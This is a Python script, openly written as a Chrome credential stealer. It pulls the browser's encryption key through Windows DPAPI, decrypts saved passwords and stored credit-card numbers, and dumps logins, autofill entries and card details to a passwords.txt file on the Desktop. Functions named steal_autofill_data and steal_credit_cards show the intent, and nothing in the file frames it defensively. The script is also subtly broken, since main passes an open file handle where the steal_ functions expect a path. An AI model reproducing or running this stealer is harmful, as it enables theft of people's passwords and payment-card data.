import os
import json
import base64
import sqlite3
import win32crypt
from Crypto.Cipher import AES
import shutil
from datetime import timezone, datetime, timedelta

def get_chrome_datetime(chromedate):
    return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = json.loads(f.read())

    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    key = key[5:]
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_password(password, key):
    try:
        if password[:3] == b'v10' or password[:3] == b'v11':
            iv = password[3:15]
            payload = password[15:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            decrypted = cipher.decrypt(payload)[:-16].decode()
            return decrypted
        else:
            return win32crypt.CryptUnprotectData(password, None, None, None, 0)[1].decode()
    except:
        return ""

def steal_autofill_data(output_file, key):
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                           "Google", "Chrome", "User Data", "default", "Web Data")
    filename = "AutofillData.db"
    shutil.copyfile(db_path, filename)

    with open(output_file, "a", encoding="utf-8") as f:
        db = sqlite3.connect(filename)
        cursor = db.cursor()
        cursor.execute("SELECT name, value FROM autofill")

        f.write("\n\n--- Autofill Data ---\n")
        for row in cursor.fetchall():
            name, value = row
            f.write(f"Name: {name}\nValue: {value}\n")
            f.write("-" * 40 + "\n")

        cursor.close()
        db.close()

    os.remove(filename)

def steal_credit_cards(output_file, key):
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                           "Google", "Chrome", "User Data", "default", "Web Data")
    filename = "CreditCardData.db"
    shutil.copyfile(db_path, filename)

    with open(output_file, "a", encoding="utf-8") as f:
        db = sqlite3.connect(filename)
        cursor = db.cursor()
        cursor.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")

        f.write("\n\n--- Credit Card Info ---\n")
        for row in cursor.fetchall():
            name, month, year, encrypted_number = row
            card_number = decrypt_password(encrypted_number, key)
            f.write(f"Cardholder Name: {name}\nCard Number: {card_number}\nExpiry: {month}/{year}\n")
            f.write("-" * 40 + "\n")

        cursor.close()
        db.close()

    os.remove(filename)

def main():
    key = get_encryption_key()
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                            "Google", "Chrome", "User Data", "default", "Login Data")
    filename = "ChromeData.db"
    shutil.copyfile(db_path, filename)

    output_dir = os.path.join(os.environ["USERPROFILE"], "Desktop")
    os.makedirs(output_dir, exist_ok=True)
    output_file = os.path.join(output_dir, "passwords.txt")

    with open(output_file, "w", encoding="utf-8") as f:
        db = sqlite3.connect(filename)
        cursor = db.cursor()
        cursor.execute("SELECT origin_url, action_url, username_value, password_value, date_created, date_last_used FROM logins ORDER BY date_created")

        for row in cursor.fetchall():
            origin_url = row[0]
            action_url = row[1]
            username = row[2]
            password = decrypt_password(row[3], key)
            date_created = row[4]
            date_last_used = row[5]

            if username or password:
                f.write(f"Origin URL: {origin_url}\n")
                f.write(f"Action URL: {action_url}\n")
                f.write(f"Username: {username}\n")
                f.write(f"Password: {password}\n")

            if date_created != 86400000000 and date_created:
                f.write(f"Creation date: {str(get_chrome_datetime(date_created))}\n")
            if date_last_used != 86400000000 and date_last_used:
                f.write(f"Last Used: {str(get_chrome_datetime(date_last_used))}\n")

            f.write("=" * 50 + "\n")
        steal_autofill_data(f, key)
        steal_credit_cards(f, key)


        cursor.close()
        db.close()

    os.remove(filename)
    print(f"Passwords saved to: {output_file}")

if __name__ == "__main__":
    main()


input("Press Enter to exit...")
